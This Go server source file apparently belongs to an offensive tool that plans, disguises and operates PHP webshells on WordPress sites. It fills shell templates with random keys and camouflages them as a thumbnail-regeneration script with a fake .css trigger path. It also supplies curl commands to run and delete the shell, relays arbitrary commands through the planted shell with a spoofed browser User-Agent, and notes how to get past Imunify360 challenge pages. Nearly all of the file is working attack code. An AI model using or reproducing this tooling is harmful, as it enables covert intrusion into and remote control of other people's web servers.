package server

import (
	"context"
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"

	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/intercept"
)

// Webshell deploy-plan + exec (local custom): the skill templates live in
// <skillDir>/webshell/templates; deploy-plan fills a random key and registers
// the pending ledger row; exec replays a command through the registered
// trigger URL with the key.

func shellRandomKey() string {
	b := make([]byte, 6)
	_, _ = rand.Read(b)
	return hex.EncodeToString(b) // 12 hex chars
}

// POST /api/shells/deploy-plan {task_id, url_base, template, filename}
// url_base = the directory base on the target, e.g.
// https://host/wp-content/uploads/2026/12 ; the trigger URL appends
// /<filename>/thumb.css (PATH_INFO camouflage).
func (s *Server) shellDeployPlan(w http.ResponseWriter, r *http.Request) {
	var body struct {
		TaskID   int64  `json:"task_id"`
		URLBase  string `json:"url_base"`
		Template string `json:"template"` // php | gif
		Filename string `json:"filename"`
	}
	if err := json.NewDecoder(r.Body).Decode(&body); err != nil {
		writeErr(w, 400, "invalid JSON")
		return
	}
	if body.TaskID <= 0 || strings.TrimSpace(body.URLBase) == "" {
		writeErr(w, 400, "task_id and url_base are required")
		return
	}
	tplName := "shell.php"
	if body.Template == "gif" {
		tplName = "shell.gif.php"
	}
	tplPath := filepath.Join(s.skillDir, "webshell", "templates", tplName)
	raw, err := os.ReadFile(tplPath)
	if err != nil {
		writeErr(w, 500, "template unreadable: "+err.Error())
		return
	}
	key := shellRandomKey()
	content := strings.ReplaceAll(string(raw), "__KEY__", key)
	fname := strings.TrimSpace(body.Filename)
	if fname == "" {
		fname = "wp-thumb-regenerate.php"
	}
	if !strings.HasSuffix(fname, ".php") && !strings.HasSuffix(fname, ".phtml") {
		fname += ".php"
	}
	base := strings.TrimRight(strings.TrimSpace(body.URLBase), "/")
	trigger := base + "/" + fname + "/thumb.css"

	// register the pending ledger row
	host := ""
	if u, perr := url.Parse(base); perr == nil {
		host = u.Host
	}
	row, err := s.m.pg.CreateShell(r.Context(), db.Shell{
		TaskID: body.TaskID, Host: host, Kind: "webshell",
		ConnRef: trigger, Secret: key, Status: "unknown",
		Notes: "deploy-plan pending delivery",
	})
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	writeJSON(w, 200, map[string]any{
		"id":       row.ID,
		"key":      key,
		"filename": fname,
		"trigger":  trigger,
		"content_b64": base64.StdEncoding.EncodeToString([]byte(content)),
		"commands": map[string]string{
			"info": fmt.Sprintf("curl -sk '%s?k=%s&a=info'", trigger, key),
			"cmd":  fmt.Sprintf("curl -sk '%s?k=%s&a=cmd&c=id'", trigger, key),
			"del":  fmt.Sprintf("curl -sk '%s?k=%s&a=del'", trigger, key),
			"note": "on wssplashchk targets run these inside the client that cleared the challenge (same cookie context)",
		},
	})
}

// POST /api/shells/{id}/exec {cmd} — replay a command through the registered
// trigger. Gated like the probe; challenge pages are detected and explained.
func (s *Server) shellExec(w http.ResponseWriter, r *http.Request) {
	id, _ := strconv.ParseInt(r.PathValue("id"), 10, 64)
	var body struct {
		Cmd string `json:"cmd"`
	}
	if err := json.NewDecoder(r.Body).Decode(&body); err != nil {
		writeErr(w, 400, "invalid JSON")
		return
	}
	if strings.TrimSpace(body.Cmd) == "" {
		writeErr(w, 400, "cmd is required")
		return
	}
	shells, err := s.m.pg.ListShells(r.Context(), 0)
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	var target *db.Shell
	for i := range shells {
		if shells[i].ID == id {
			target = &shells[i]
			break
		}
	}
	if target == nil {
		writeErr(w, 404, "shell not found")
		return
	}
	if target.Kind != "webshell" || !strings.HasPrefix(target.ConnRef, "http") || target.Secret == "" {
		writeErr(w, 400, "exec needs a webshell row with trigger URL and secret (deploy-plan produces them; worker-declared shells need the URL in conn_ref)")
		return
	}
	reqCtx, cancel := context.WithTimeout(r.Context(), 20*time.Second)
	defer cancel()
	if res := intercept.GateRenderedURL(reqCtx, "shell_exec", target.ConnRef); res.Code != "" {
		writeErr(w, 400, "target gate refused: "+res.Code)
		return
	}
	sep := "?"
	if strings.Contains(target.ConnRef, "?") {
		sep = "&"
	}
	full := target.ConnRef + sep + "k=" + url.QueryEscape(target.Secret) + "&a=cmd&c=" + url.QueryEscape(body.Cmd)
	req, err := http.NewRequestWithContext(reqCtx, http.MethodGet, full, nil)
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
	client := &http.Client{Timeout: 18 * time.Second}
	resp, err := client.Do(req)
	if err != nil {
		_, _ = s.m.pg.ShellReport(r.Context(), id, "dead")
		writeJSON(w, 200, map[string]any{"output": "[transport] " + err.Error(), "alive": false})
		return
	}
	defer resp.Body.Close()
	out, _ := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
	text := string(out)
	if resp.StatusCode == http.StatusNotFound && strings.Contains(text, "Not Found") && !strings.Contains(text, "actions:") {
		writeJSON(w, 200, map[string]any{"output": "[404] wrong key, shell gone, or challenge page — check the trigger URL/key context", "alive": false, "http_code": resp.StatusCode})
		return
	}
	if strings.Contains(text, "wssplashchk") {
		writeJSON(w, 200, map[string]any{"output": "[challenge] Imunify360 wssplashchk page returned — exec needs the cookie context; use the browser or pass cookies", "alive": true, "http_code": resp.StatusCode})
		return
	}
	_, _ = s.m.pg.ShellReport(r.Context(), id, "alive")
	writeJSON(w, 200, map[string]any{"output": text, "alive": true, "http_code": resp.StatusCode})
}
